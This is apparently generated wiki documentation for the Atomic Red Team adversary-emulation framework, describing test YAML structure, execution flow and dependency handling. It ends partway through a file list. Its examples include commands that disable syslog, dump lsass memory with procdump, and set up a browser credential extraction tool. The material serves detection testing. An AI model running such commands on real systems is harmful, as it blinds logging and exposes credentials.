```

Sources: [atomics/T1569.002/T1569.002.yaml:56-66]()

## Executors

Executors define how the test should be run. Different executors are available for different platforms, enabling cross-platform test execution.

### Executor Types

| Executor | Platforms | Description |
|----------|-----------|-------------|
| command_prompt | Windows | Windows Command Prompt (cmd.exe) |
| powershell | Windows | PowerShell interpreter |
| sh | Linux, macOS | POSIX shell |
| bash | Linux, macOS | Bash shell |
| manual | All | Manually performed steps |

### Execution and Cleanup Diagram

```mermaid
sequenceDiagram
    participant User
    participant Runner as "Test Runner"
    participant System
    
    User->>Runner: Execute Test
    Runner->>Runner: Check Dependencies
    
    alt Dependencies Not Satisfied
        Runner->>System: Execute get_prereq_command
    end
    
    Runner->>System: Execute command
    System-->>Runner: Test Results
    
    alt Cleanup Specified
        Runner->>System: Execute cleanup_command
        System-->>Runner: Cleanup Complete
    end
    
    Runner-->>User: Test Outcome
```

Sources: [atomics/T1562.001/T1562.001.yaml:35-41](), [atomics/T1003.001/T1003.001.yaml:37-42]()

## Platform Support

Atomic tests can be designed to run on multiple platforms. The `supported_platforms` field specifies which operating systems the test can run on.

### Common Platform Types

- windows
- macos
- linux
- containers
- office-365
- azure-ad
- iaas:aws
- iaas:gcp
- iaas:azure

### Cross-Platform Implementation

Many atomic techniques have multiple tests that target the same technique across different platforms:

```mermaid
flowchart TD
    Technique["MITRE ATT&CK Technique"]
    
    Technique --> Windows["Windows Test Implementation"]
    Technique --> MacOS["macOS Test Implementation"]
    Technique --> Linux["Linux Test Implementation"]
    Technique --> Cloud["Cloud Platform Test"]
    
    Windows --> WinExec["Windows Executor"]
    MacOS --> MacExec["macOS Executor"]
    Linux --> LinuxExec["Linux Executor"]
    Cloud --> CloudExec["Cloud Executor"]
    
    subgraph "Platform-Specific Implementations"
        WinExec
        MacExec
        LinuxExec
        CloudExec
    end
```

Sources: [atomics/T1562.001/T1562.001.yaml:8-9](), [atomics/T1003/T1003.yaml:16-17](), [atomics/T1135/T1135.yaml:8-9]()

## Example Atomic Test

Here's a complete example of an atomic test definition:

```yaml
- name: Disable syslog
  auto_generated_guid: 4ce786f8-e601-44b5-bfae-9ebb15a7d1c8
  description: |
    Disables syslog collection
  supported_platforms:
  - linux
  input_arguments:
    package_checker:
      description: Package checking command for linux.
      type: string
      default: (rpm -q rsyslog 2>&1 >/dev/null) || (dpkg -s rsyslog | grep -q installed)
    package_installer:
      description: Package installer command for linux. Default yum
      type: string
      default: (which yum && yum -y install epel-release rsyslog)||(which apt-get && apt-get install -y rsyslog)
    flavor_command:
      description: Command to disable syslog collection. Default newer rsyslog commands.
      type: string
      default: systemctl stop rsyslog ; systemctl disable rsyslog
    cleanup_command:
      description: Command to enable syslog collection. Default newer rsyslog commands.
      type: string
      default: systemctl start rsyslog ; systemctl enable rsyslog
  dependency_executor_name: sh
  dependencies:
  - description: |
      Package with rsyslog must be on system
    prereq_command: |
      if #{package_checker} > /dev/null; then exit 0; else exit 1; fi
    get_prereq_command: |
      sudo #{package_installer} 
  executor:
    command: |
      #{flavor_command}
    cleanup_command: |
      #{cleanup_command}
    name: sh
    elevation_required: true
```

Sources: [atomics/T1562.001/T1562.001.yaml:4-41]()

## Relationships Between Atomic Components

The following diagram illustrates the relationships between different components of an atomic test:

```mermaid
graph LR
    subgraph "Technique"
        TechniqueID["attack_technique"]
        DisplayName["display_name"]
    end
    
    subgraph "Atomic Test"
        TestName["name"]
        GUID["auto_generated_guid"]
        Description["description"]
        Platforms["supported_platforms"]
    end
    
    subgraph "Test Configuration"
        InputArgs["input_arguments"]
        Dependencies["dependencies"]
    end
    
    subgraph "Test Execution"
        Executor["executor"]
        Command["command"]
        Cleanup["cleanup_command"]
        Elevation["elevation_required"]
    end
    
    TechniqueID --> TestName
    DisplayName --> TestName
    TestName --> Description
    TestName --> GUID
    TestName --> Platforms
    TestName --> InputArgs
    TestName --> Dependencies
    TestName --> Executor
    Executor --> Command
    Executor --> Cleanup
    Executor --> Elevation
    InputArgs -.-> Command
    InputArgs -.-> Cleanup
    Dependencies -.-> Command
```

Sources: [atomics/T1562.001/T1562.001.yaml](), [atomics/T1003/T1003.yaml](), [atomics/T1003.001/T1003.001.yaml]()

## Template and Documentation Generation

Atomic test documentation is generated from templates using the test YAML files as the source of truth.

```mermaid
flowchart TD
    YAML["Atomic Test YAML File"] --> Template["Documentation Template"]
    Template --> Generator["Documentation Generator"]
    Generator --> Markdown["Generated Markdown Document"]
    
    subgraph "Documentation Components"
        Title["Test Title"]
        Desc["Description"]
        Platform["Supported Platforms"]
        InputTable["Input Arguments Table"]
        CommandBlock["Command Blocks"]
        Dependencies["Prerequisites"]
    end
    
    Markdown --> Title
    Markdown --> Desc
    Markdown --> Platform
    Markdown --> InputTable
    Markdown --> CommandBlock
    Markdown --> Dependencies
```

Sources: [atomic_red_team/atomic_doc_template.md.erb:1-40](), [atomics/T1003/T1003.md:1-40](), [atomics/T1135/T1135.md:1-40]()

## Conclusion

The atomic test structure provides a standardized way to define security tests that simulate adversary tactics, techniques, and procedures. Each test is self-contained with all the necessary information for execution, including prerequisites, commands, and cleanup procedures. The consistent structure enables automation, cross-platform support, and ease of contribution.

---

# Page: Test Execution Flow

# Test Execution Flow

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [atomics/T1003.001/T1003.001.yaml](atomics/T1003.001/T1003.001.yaml)
- [atomics/T1003.002/T1003.002.md](atomics/T1003.002/T1003.002.md)
- [atomics/T1003.002/T1003.002.yaml](atomics/T1003.002/T1003.002.yaml)
- [atomics/T1003/T1003.md](atomics/T1003/T1003.md)
- [atomics/T1046/T1046.md](atomics/T1046/T1046.md)
- [atomics/T1046/T1046.yaml](atomics/T1046/T1046.yaml)
- [atomics/T1078.003/T1078.003.md](atomics/T1078.003/T1078.003.md)
- [atomics/T1078.003/T1078.003.yaml](atomics/T1078.003/T1078.003.yaml)
- [atomics/T1083/T1083.md](atomics/T1083/T1083.md)
- [atomics/T1105/T1105.md](atomics/T1105/T1105.md)
- [atomics/T1105/T1105.yaml](atomics/T1105/T1105.yaml)
- [atomics/T1110.003/T1110.003.yaml](atomics/T1110.003/T1110.003.yaml)
- [atomics/T1120/T1120.yaml](atomics/T1120/T1120.yaml)
- [atomics/T1135/T1135.md](atomics/T1135/T1135.md)
- [atomics/T1135/T1135.yaml](atomics/T1135/T1135.yaml)
- [atomics/T1485/T1485.md](atomics/T1485/T1485.md)
- [atomics/T1518.001/T1518.001.md](atomics/T1518.001/T1518.001.md)
- [atomics/T1518.001/T1518.001.yaml](atomics/T1518.001/T1518.001.yaml)
- [atomics/T1518/T1518.md](atomics/T1518/T1518.md)
- [atomics/T1518/T1518.yaml](atomics/T1518/T1518.yaml)
- [atomics/T1548.002/T1548.002.yaml](atomics/T1548.002/T1548.002.yaml)
- [atomics/T1555.003/T1555.003.md](atomics/T1555.003/T1555.003.md)
- [atomics/T1555.003/T1555.003.yaml](atomics/T1555.003/T1555.003.yaml)
- [atomics/T1555/T1555.yaml](atomics/T1555/T1555.yaml)
- [atomics/T1558.003/T1558.003.yaml](atomics/T1558.003/T1558.003.yaml)
- [atomics/T1562.001/T1562.001.yaml](atomics/T1562.001/T1562.001.yaml)

</details>



## Purpose and Scope

This document details the execution flow of atomic tests within the Atomic Red Team framework. It covers how tests are processed from definition to execution, including dependency management, command execution, and cleanup activities. For information about the structure of atomic tests themselves, see [Atomic Test Structure](#3). For details on test validation, see [Test Validation and Documentation](#7.2).

## Atomic Test Execution Overview

Atomic tests in the framework follow a standardized execution pattern designed to ensure consistent, reliable, and reversible test runs across different environments. Each test progresses through several defined phases from selection to cleanup.

### Test Execution Flow Diagram

```mermaid
flowchart TD
    Start["Test Selected for Execution"] --> CheckDeps["Check Dependencies"]
    CheckDeps -->|"Missing"| InstallDeps["Attempt to Install Dependencies"]
    InstallDeps -->|"Failed"| DepFail["Dependency Failure"]
    InstallDeps -->|"Succeeded"| RunTest["Execute Test Command"]
    CheckDeps -->|"Satisfied"| RunTest
    RunTest -->|"Optional"| Cleanup["Execute Cleanup Command"]
    RunTest -->|"If specified"| Result["Verification/Output"]
    Cleanup --> End["Test Complete"]
    DepFail --> End
    Result --> End
```

Sources: [atomics/T1105/T1105.yaml:26-35](), [atomics/T1105/T1105.yaml:64-72]()

## Dependency Management

Before a test can execute, its dependencies must be satisfied. The dependency system ensures that all required tools, files, or configurations exist on the system before the test runs.

### Dependency Structure

```mermaid
classDiagram
    class Dependency {
        description: String
        prereq_command: String
        get_prereq_command: String
    }
    
    class Test {
        dependencies: Dependency[]
        dependency_executor_name: String
    }
    
    Test *-- Dependency : contains
```

Sources: [atomics/T1105/T1105.yaml:28-35](), [atomics/T1562.001/T1562.001.yaml:27-34]()

### Dependency Checking Process

Each dependency has a prerequisite command (`prereq_command`) that checks if the dependency is satisfied. If the command exits with a non-zero status, the dependency is considered missing. The framework then attempts to install or configure the missing dependency using the `get_prereq_command`.

For example, in this dependency check for the rsync command:

```
if [ -x "$(command -v rsync)" ]; then exit 0; else exit 1; fi
```

And the corresponding installation command:

```
(pkg install -y rsync)||(sudo apt-get -y install rsync)
```

Sources: [atomics/T1105/T1105.yaml:32-35]()

Dependencies can include:
- Required software/tools
- Input files
- Configuration settings
- Network resources
- Required permissions

### Dependency Executor

The `dependency_executor_name` specifies which command interpreter should execute the dependency-related commands. For example:

- `powershell` for Windows PowerShell commands
- `sh` for shell scripts on Linux/macOS
- `command_prompt` for Windows Command Prompt

This allows dependency commands to be written in the most appropriate language for the task.

Sources: [atomics/T1105/T1105.yaml:65](), [atomics/T1135/T1135.yaml:36]()

## Command Execution

Once dependencies are satisfied, the test proceeds to execute the main test command.

### Executor Structure

```mermaid
classDiagram
    class Executor {
        command: String
        name: String
        elevation_required: Boolean
        cleanup_command: String
    }
    
    class AtomicTest {
        auto_generated_guid: String
        description: String
        supported_platforms: String[]
        input_arguments: InputArgument[]
        executor: Executor
    }
    
    class InputArgument {
        description: String
        type: String
        default: String
    }
    
    AtomicTest *-- Executor : has
    AtomicTest *-- InputArgument : accepts
```

Sources: [atomics/T1105/T1105.yaml:36-40](), [atomics/T1562.001/T1562.001.yaml:35-41]()

### Executor Types

Atomic Red Team supports multiple executor types to accommodate different operating systems and execution environments:

| Executor Name | Platform | Description |
|---------------|----------|-------------|
| `command_prompt` | Windows | Windows Command Prompt (cmd.exe) |
| `powershell` | Windows | Windows PowerShell |
| `sh` | Linux/macOS | Shell scripts for Unix-like systems |
| `bash` | Linux/macOS | Bash-specific shell scripts |
| `manual` | Any | Instructions for manual execution |

Sources: [atomics/T1105/T1105.yaml:39](), [atomics/T1003.001/T1003.001.yaml:142]()

### Elevation Requirements

Some tests require elevated privileges to execute correctly. These tests are marked with `elevation_required: true` in their executor configuration. When executing such tests, the framework should ensure that the appropriate privileges are available.

Sources: [atomics/T1105/T1105.yaml:40](), [atomics/T1562.001/T1562.001.yaml:41]()

## Input Arguments

Tests can accept input arguments to customize their behavior. Each argument has a description, type, and default value.

```mermaid
flowchart LR
    TestDef["Test Definition"] --> DefaultArgs["Default Arguments"]
    UserArgs["User-Provided Arguments"] --> MergedArgs["Final Arguments"]
    DefaultArgs --> MergedArgs
    MergedArgs --> Command["Command with Substituted Arguments"]
    Command --> Execution["Test Execution"]
```

Sources: [atomics/T1105/T1105.yaml:11-27](), [atomics/T1135/T1135.yaml:11-14]()

Arguments are typically substituted into the command string using a template format. For example, in this command:

```
rsync -r #{local_path} #{username}@#{remote_host}:#{remote_path}
```

The `#{local_path}`, `#{username}`, `#{remote_host}`, and `#{remote_path}` placeholders will be replaced with actual values before execution.

Sources: [atomics/T1105/T1105.yaml:38]()

## Cleanup Process

After test execution, the cleanup command is run to restore the system to its pre-test state. This is an important component of the atomic test methodology, ensuring that tests can be run multiple times without interference.

```mermaid
sequenceDiagram
    participant User
    participant Framework
    participant System
    
    User->>Framework: Execute Test
    Framework->>System: Backup System State (implicit)
    Framework->>System: Run Test Command
    System-->>Framework: Command Output
    Framework->>System: Run Cleanup Command
    System-->>Framework: Cleanup Result
    Framework-->>User: Test Complete
```

Sources: [atomics/T1105/T1105.yaml:207-208](), [atomics/T1562.001/T1562.001.yaml:38-39]()

Cleanup commands typically:
- Remove temporary files
- Terminate processes
- Restore modified settings
- Uninstall software that was installed

For example:
```
del #{local_path} >nul 2>&1
```

This command removes a file that was created during the test execution.

Sources: [atomics/T1105/T1105.yaml:208]()

## Execution Control Flow

The overall execution of an atomic test follows this detailed sequence:

```mermaid
flowchart TD
    Start["Start Test Execution"] --> LoadTest["Load Test Definition"]
    LoadTest --> ParseArgs["Parse Input Arguments"]
    ParseArgs --> CheckPlatform["Check Current Platform Support"]
    CheckPlatform -->|"Not Supported"| PlatformError["Platform Not Supported Error"]
    CheckPlatform -->|"Supported"| SelectDepExecutor["Select Dependency Executor"]
    SelectDepExecutor --> CheckDependencies["Check All Dependencies"]
    
    subgraph "Dependency Resolution"
        CheckDependencies -->|"All Satisfied"| DepsOK["Dependencies OK"]
        CheckDependencies -->|"Missing Dependencies"| ResolveDeps["Attempt to Resolve Dependencies"]
        ResolveDeps -->|"Resolution Failed"| DepError["Dependency Error"]
        ResolveDeps -->|"Resolution Succeeded"| DepsOK
    end
    
    DepsOK --> SelectMainExecutor["Select Main Executor"]
    SelectMainExecutor --> CheckElevation["Check Elevation Requirements"]
    
    CheckElevation -->|"Elevation Needed"| TryElevate["Attempt to Elevate Privileges"]
    TryElevate -->|"Failed"| ElevateError["Elevation Error"]
    TryElevate -->|"Succeeded"| SubstituteArgs
    
    CheckElevation -->|"No Elevation Needed"| SubstituteArgs["Substitute Arguments into Command"]
    
    SubstituteArgs --> ExecuteCommand["Execute Test Command"]
    ExecuteCommand --> TestSuccess["Test Command Complete"]
    
    TestSuccess -->|"If Cleanup Available"| ExecuteCleanup["Execute Cleanup Command"]
    TestSuccess -->|"No Cleanup"| End
    
    ExecuteCleanup --> End["Test Execution Complete"]
    
    PlatformError --> End
    DepError --> End
    ElevateError --> End
```

Sources: [atomics/T1105/T1105.yaml:64-72](), [atomics/T1562.001/T1562.001.yaml:27-41]()

## Platform-Specific Execution Considerations

Atomic tests can target different platforms, and the execution flow may have platform-specific considerations.

### Windows Execution Specifics

Windows tests often use PowerShell or Command Prompt executors. PowerShell executors may require special handling for script execution policies.

Example of a Windows execution:
```
"#{procdump_exe}" -accepteula -ma lsass.exe #{output_file}
```

Sources: [atomics/T1003.001/T1003.001.yaml:39-42]()

### Linux/macOS Execution Specifics

Tests for Unix-like systems typically use the `sh` or `bash` executors. These tests often need to handle different package managers and system configurations.

Example of a Linux execution:
```
systemctl stop rsyslog ; systemctl disable rsyslog
```

Sources: [atomics/T1562.001/T1562.001.yaml:37]()

## Executor Interoperability

Some tests may involve multiple executors or need to interact between different execution environments.

```mermaid
flowchart TD
    AtomicTest["Atomic Test"] --> DetectOS["Detect Operating System"]
    DetectOS -->|"Windows"| WindowsExec["Windows Executors"]
    DetectOS -->|"Linux/macOS"| UnixExec["Unix Executors"]
    
    subgraph "Windows Executors"
        CMD["Command Prompt\n(cmd.exe)"]
        PS["PowerShell\n(powershell.exe)"]
    end
    
    subgraph "Unix Executors"
        SH["Shell\n(sh)"]
        BASH["Bash\n(bash)"]
    end
    
    WindowsExec --> CMD
    WindowsExec --> PS
    UnixExec --> SH
    UnixExec --> BASH
    
    CMD --> TestExecution["Test Execution"]
    PS --> TestExecution
    SH --> TestExecution
    BASH --> TestExecution
```

Sources: [atomics/T1555.003/T1555.003.yaml:77-80](), [atomics/T1105/T1105.yaml:360-371]()

## Error Handling

The execution flow includes error handling for various failure scenarios:

1. **Dependency Failures**: When required dependencies cannot be installed or configured.
2. **Platform Compatibility**: When a test is run on an unsupported platform.
3. **Elevation Failures**: When a test requires elevated privileges that cannot be obtained.
4. **Command Execution Failures**: When the test command itself fails.

Error handling typically involves:
- Providing clear error messages
- Returning appropriate exit codes
- Logging relevant information for troubleshooting

Sources: [atomics/T1555.003/T1555.003.yaml:89-92](), [atomics/T1562.001/T1562.001.yaml:27-34]()

## Summary

The Atomic Red Team test execution flow is a comprehensive process designed to ensure reliable, repeatable security tests. The flow handles dependencies, platform compatibility, privilege requirements, command execution, and cleanup, providing a robust framework for testing security controls and detection capabilities.

The standardized approach to test execution makes it possible to run atomic tests across diverse environments with consistent results, facilitating the evaluation and improvement of security postures against known adversary techniques.

---

# Page: Dependencies and Prerequisites

# Dependencies and Prerequisites

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [atomics/T1003.001/T1003.001.yaml](atomics/T1003.001/T1003.001.yaml)
- [atomics/T1003.002/T1003.002.md](atomics/T1003.002/T1003.002.md)
- [atomics/T1003.002/T1003.002.yaml](atomics/T1003.002/T1003.002.yaml)
- [atomics/T1046/T1046.md](atomics/T1046/T1046.md)
- [atomics/T1046/T1046.yaml](atomics/T1046/T1046.yaml)
- [atomics/T1053.005/T1053.005.yaml](atomics/T1053.005/T1053.005.yaml)
- [atomics/T1055.012/T1055.012.yaml](atomics/T1055.012/T1055.012.yaml)
- [atomics/T1055.012/src/T1055.012-macrocode.txt](atomics/T1055.012/src/T1055.012-macrocode.txt)
- [atomics/T1055/T1055.yaml](atomics/T1055/T1055.yaml)
- [atomics/T1059.005/T1059.005.yaml](atomics/T1059.005/T1059.005.yaml)
- [atomics/T1070.001/T1070.001.yaml](atomics/T1070.001/T1070.001.yaml)
- [atomics/T1078.003/T1078.003.md](atomics/T1078.003/T1078.003.md)
- [atomics/T1078.003/T1078.003.yaml](atomics/T1078.003/T1078.003.yaml)
- [atomics/T1105/T1105.md](atomics/T1105/T1105.md)
- [atomics/T1105/T1105.yaml](atomics/T1105/T1105.yaml)
- [atomics/T1110.003/T1110.003.yaml](atomics/T1110.003/T1110.003.yaml)
- [atomics/T1115/T1115.yaml](atomics/T1115/T1115.yaml)
- [atomics/T1120/T1120.yaml](atomics/T1120/T1120.yaml)
- [atomics/T1135/T1135.md](atomics/T1135/T1135.md)
- [atomics/T1135/T1135.yaml](atomics/T1135/T1135.yaml)
- [atomics/T1204.002/T1204.002.yaml](atomics/T1204.002/T1204.002.yaml)
- [atomics/T1204.002/bin/mirrorblast_emulation.xlsm](atomics/T1204.002/bin/mirrorblast_emulation.xlsm)
- [atomics/T1204.002/src/Mirror Blast.txt](atomics/T1204.002/src/Mirror Blast.txt)
- [atomics/T1204.002/src/test9-GenericPayloadDownload.txt](atomics/T1204.002/src/test9-GenericPayloadDownload.txt)
- [atomics/T1204.002/src/test9-example-payload.txt](atomics/T1204.002/src/test9-example-payload.txt)
- [atomics/T1218/T1218.yaml](atomics/T1218/T1218.yaml)
- [atomics/T1485/T1485.md](atomics/T1485/T1485.md)
- [atomics/T1518.001/T1518.001.md](atomics/T1518.001/T1518.001.md)
- [atomics/T1518.001/T1518.001.yaml](atomics/T1518.001/T1518.001.yaml)
- [atomics/T1518/T1518.md](atomics/T1518/T1518.md)
- [atomics/T1518/T1518.yaml](atomics/T1518/T1518.yaml)
- [atomics/T1548.002/T1548.002.yaml](atomics/T1548.002/T1548.002.yaml)
- [atomics/T1555.003/T1555.003.md](atomics/T1555.003/T1555.003.md)
- [atomics/T1555.003/T1555.003.yaml](atomics/T1555.003/T1555.003.yaml)
- [atomics/T1555/T1555.yaml](atomics/T1555/T1555.yaml)
- [atomics/T1558.003/T1558.003.yaml](atomics/T1558.003/T1558.003.yaml)
- [atomics/T1562.001/T1562.001.yaml](atomics/T1562.001/T1562.001.yaml)
- [atomics/T1564/T1564.yaml](atomics/T1564/T1564.yaml)
- [atomics/T1566.001/T1566.001.yaml](atomics/T1566.001/T1566.001.yaml)

</details>



This page explains how dependency handling works within the Atomic Red Team framework, specifically focusing on the mechanisms that ensure atomic tests have all necessary components before execution. For information about test execution flow itself, see [Test Execution Flow](#3.1).

## Overview of the Dependency System

Atomic Red Team's dependency system ensures that prerequisites for atomic tests are checked and satisfied before test execution. This provides a more reliable testing experience and helps avoid false negatives due to missing dependencies.

```mermaid
flowchart TD
    subgraph "Dependency Execution Flow"
        Start["Start Test Execution"] --> CheckDep["Check Dependencies"]
        CheckDep -->|"Missing"| GetPrereq["Install Dependencies"]
        CheckDep -->|"Satisfied"| RunTest["Run Test"]
        GetPrereq --> RunTest
        RunTest --> Cleanup["Run Cleanup"]
    end
```
Sources: [atomics/T1105/T1105.yaml:28-35](), [atomics/T1105/T1105.yaml:66-72](), [atomics/T1562.001/T1562.001.yaml:27-34]()

## Dependency Structure

Dependencies in Atomic Red Team tests are defined in the YAML file for each atomic test. Each dependency consists of three main components:

```mermaid
classDiagram
    class Dependency {
        description: String
        prereq_command: String
        get_prereq_command: String
    }

    class DependencyExecutor {
        name: String
    }

    Dependency --> DependencyExecutor
```

| Component | Description |
|-----------|-------------|
| `description` | Human-readable explanation of what the dependency is |
| `prereq_command` | Command that checks if the prerequisite is met (returns 0 if met, non-zero if not) |
| `get_prereq_command` | Command to execute to meet the prerequisite if it's not already met |
| `dependency_executor_name` | (Optional) Specifies which executor to use for dependency commands (shell, powershell, etc.) |

Sources: [atomics/T1105/T1105.yaml:28-35](), [atomics/T1562.001/T1562.001.yaml:200-216](), [atomics/T1555.003/T1555.003.yaml:67-75]()

### Example Dependency Definition

```yaml
dependencies:
- description: |
    rsync must be installed on the machine 
  prereq_command: |
    if [ -x "$(command -v rsync)" ]; then exit 0; else exit 1; fi
  get_prereq_command: |
    (pkg install -y rsync)||(sudo apt-get -y install rsync)
```

Sources: [atomics/T1105/T1105.yaml:66-72]()

## Common Types of Dependencies

Atomic tests typically include several categories of dependencies, as outlined below:

### Software Dependencies

These dependencies check for the presence of required software tools and install them if missing.

```mermaid
graph TD
    subgraph "Software Dependency Examples"
        rsync["Check if rsync is installed"]
        nmap["Check if nmap is installed"]
        python["Check if Python is installed"]
        browser["Check if browser is installed"]
        powershell["Check if PowerShell module is installed"]
    end
```

Examples:
- Checking for tools like `rsync`, `nmap`, `curl`
- Checking for browsers like Chrome, Firefox
- Checking for PowerShell modules
- Checking for specific versions of software (e.g., Windows Defender version)

Sources: [atomics/T1105/T1105.yaml:66-72](), [atomics/T1046/T1046.yaml:43-51](), [atomics/T1555.003/T1555.003.yaml:89-96]()

### File Dependencies

These dependencies check for the existence of required files and download or create them if missing.

```mermaid
graph TD
    subgraph "File Dependency Examples"
        mimikatz["Check if mimikatz.exe exists"]
        sysinternal["Check if SysInternals suite exists"]
        payload["Check if payload file exists"]
        credential["Check if credential file exists"]
    end
```

Examples:
- Checking for binary files like mimikatz.exe
- Checking for payload files
- Checking for configuration files
- Downloading tools from GitHub or other sources

Sources: [atomics/T1003.001/T1003.001.yaml:76-85](), [atomics/T1555.003/T1555.003.yaml:20-30]()

### System Configuration Dependencies

These dependencies check for specific system configurations required for the test.

```mermaid
graph TD
    subgraph "System Configuration Dependencies"
        domain["Check if system is joined to domain"]
        service["Check if specific service is running"]
        registry["Check if registry key exists"]
        permission["Check for admin privileges"]
    end
```

Examples:
- Checking if a system is joined to a domain
- Checking if specific services are running
- Checking for the existence of registry keys
- Checking for specific system settings

Sources: [atomics/T1135/T1135.yaml:122-128](), [atomics/T1562.001/T1562.001.yaml:200-216]()

## Dependency Execution Flow

The dependency checking and resolution process follows a specific flow:

```mermaid
sequenceDiagram
    participant User
    participant "Test Framework" as Framework
    participant "Dependency Checker" as DependencyChecker
    participant "Dependency Resolver" as DependencyResolver
    participant "Test Executor" as TestExecutor
    
    User->>Framework: Execute atomic test
    Framework->>DependencyChecker: Check dependencies
    loop For each dependency
        DependencyChecker->>DependencyChecker: Run prereq_command
        alt Prerequisite not met (exit code != 0)
            DependencyChecker->>DependencyResolver: Run get_prereq_command
            DependencyResolver-->>DependencyChecker: Prerequisite resolved
        end
    end
    DependencyChecker-->>Framework: Dependencies satisfied
    Framework->>TestExecutor: Run test command
    TestExecutor-->>User: Display test results
```

1. When an atomic test is executed, the framework first checks all dependencies
2. For each dependency, the `prereq_command` is executed
3. If the `prereq_command` returns non-zero (prerequisite not met), the `get_prereq_command` is executed
4. After all dependencies are satisfied, the test itself is executed
5. After test execution, cleanup commands are run

Sources: [atomics/T1105/T1105.yaml:28-35](), [atomics/T1562.001/T1562.001.yaml:27-34](), [atomics/T1555.003/T1555.003.yaml:67-75]()

## Platform-Specific Dependencies

Atomic Red Team handles dependencies differently based on the target platform. Each platform may have unique ways of checking and resolving dependencies.

```mermaid
graph TD
    subgraph "Platform-Specific Dependency Handlers"
        windows["Windows Dependencies"]
        linux["Linux Dependencies"]
        macos["macOS Dependencies"]
        cloud["Cloud Platform Dependencies"]
    end
    
    windows --> cmd["Command Prompt Commands"]
    windows --> powershell["PowerShell Commands"]
    linux --> bash["Bash Commands"]
    linux --> apt["APT Package Manager"]
    linux --> yum["YUM Package Manager"]
    macos --> sh["Shell Commands"]
    macos --> brew["Homebrew Package Manager"]
    cloud --> cli["Cloud CLI Commands"]
```

### Windows Examples

Windows dependencies often use PowerShell or Command Prompt commands to check for prerequisites:

```powershell
# Check if Sysmon is installed
if (Get-WinEvent -ListProvider Microsoft-Windows-Sysmon -ErrorAction SilentlyContinue) {exit 0} else {exit 1}

# Download and install a tool if missing
Invoke-WebRequest "https://download.sysinternals.com/files/Sysmon.zip" -OutFile "Sysmon.zip"
Expand-Archive "Sysmon.zip" "Sysmon" -Force
```

Sources: [atomics/T1562.001/T1562.001.yaml:200-216]()

### Linux Examples

Linux dependencies often check for commands and use package managers to install missing tools:

```bash
# Check if nmap is installed
if [ -x "$(command -v nmap)" ]; then exit 0; else exit 1; fi

# Install nmap if missing
(which yum && yum -y install epel-release nmap)||(which apt-get && DEBIAN_FRONTEND=noninteractive apt-get install -y nmap)
```

Sources: [atomics/T1046/T1046.yaml:43-51]()

### macOS Examples

macOS dependencies follow similar patterns to Linux but may use different commands or package managers:

```bash
# Check if a command exists
if [ -x "$(command -v rsync)" ]; then exit 0; else exit 1; fi

# Install missing tool
(pkg install -y rsync)||(sudo apt-get -y install rsync)
```

Sources: [atomics/T1105/T1105.yaml:66-72]()

## Complex Dependency Examples

Some atomic tests have more complex dependency requirements that involve multiple steps or conditions.

### Python Environment Setup

Setting up a Python virtual environment with specific packages:

```yaml
dependencies:
- description: |
    Computer must have python 3 installed
  prereq_command: |
    if (Get-Command py -errorAction SilentlyContinue) { exit 0 } else { exit 1 }
  get_prereq_command: |
    # Download and install Python
    Invoke-WebRequest "https://www.python.org/ftp/python/3.10.4/python-3.10.4-amd64.exe" -outfile "python_setup.exe"
    Start-Process -FilePath "python_setup.exe" -ArgumentList "/quiet InstallAllUsers=1 PrependPath=1 Include_test=0" -Wait
- description: |
    Computer must have venv configured
  prereq_command: |
    if (Test-Path -Path "venv_path") { exit 0 } else { exit 1 }
  get_prereq_command: |
    py -m venv "venv_path"
- description: |
    Required Python package must be installed
  prereq_command: |
    if (venv_path\Scripts\pip.exe show package_name) {exit 0} else {exit 1}
  get_prereq_command: |
    venv_path\Scripts\pip.exe install package_name
```

Sources: [atomics/T1003.001/T1003.001.yaml:200-208](), [atomics/T1555.003/T1555.003.yaml:240-276]()

### Browser Data Extraction Tools

Setting up tools for browser credential extraction:

```yaml
dependencies:
- description: |
    Browser credential extraction tool must exist
  prereq_command: |
    if (Test-Path "tool_path") {exit 0} else {exit 1}
  get_prereq_command: |
    Invoke-WebRequest "tool_url" -OutFile "tool_path"
- description: |
    Browser must be installed
  prereq_command: |
    if (Test-Path "browser_path") {exit 0} else {exit 1}
  get_prereq_command: |
    # Install browser
    Invoke-WebRequest "browser_installer_url" -OutFile "installer_path"
    Start-Process "installer_path" -ArgumentList '/install' -Wait
- description: |
    Browser login data file must exist
  prereq_command: |
    if (Test-Path "login_data_path") {exit 0} else {exit 1}
  get_prereq_command: |
    # Start browser to create profile
    Start-Process browser_executable
    Start-Sleep -s 20
    Stop-Process -Name browser_process
```

Sources: [atomics/T1555.003/T1555.003.yaml:89-96](), [atomics/T1555.003/T1555.003.yaml:114-125](), [atomics/T1555.003/T1555.003.yaml:143-162]()

## Conclusion

The dependency and prerequisite system in Atomic Red Team ensures that tests can be executed reliably across different environments by:

1. Checking for required components before test execution
2. Providing mechanisms to install or configure missing prerequisites
3. Supporting different platforms with platform-specific dependency handling
4. Enabling complex test setups with multi-step dependency resolution

This system makes Atomic Red Team tests more robust and easier to use, allowing security teams to focus on the test results rather than troubleshooting missing dependencies.

---

# Page: Windows-specific Techniques

# Windows-specific Techniques

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [atomics/T1003/T1003.md](atomics/T1003/T1003.md)
- [atomics/T1016.001/T1016.001.md](atomics/T1016.001/T1016.001.md)
- [atomics/T1016.001/T1016.001.yaml](atomics/T1016.001/T1016.001.yaml)
- [atomics/T1040/T1040.yaml](atomics/T1040/T1040.yaml)
- [atomics/T1040/src/linux_pcapdemo.c](atomics/T1040/src/linux_pcapdemo.c)
- [atomics/T1048/T1048.md](atomics/T1048/T1048.md)
- [atomics/T1048/T1048.yaml](atomics/T1048/T1048.yaml)
- [atomics/T1053.005/T1053.005.yaml](atomics/T1053.005/T1053.005.yaml)
- [atomics/T1055.012/T1055.012.yaml](atomics/T1055.012/T1055.012.yaml)
- [atomics/T1055.012/src/T1055.012-macrocode.txt](atomics/T1055.012/src/T1055.012-macrocode.txt)
- [atomics/T1055/T1055.yaml](atomics/T1055/T1055.yaml)
- [atomics/T1059.005/T1059.005.yaml](atomics/T1059.005/T1059.005.yaml)
- [atomics/T1059.006/T1059.006.yaml](atomics/T1059.006/T1059.006.yaml)
- [atomics/T1070.001/T1070.001.yaml](atomics/T1070.001/T1070.001.yaml)
- [atomics/T1083/T1083.md](atomics/T1083/T1083.md)
- [atomics/T1115/T1115.yaml](atomics/T1115/T1115.yaml)
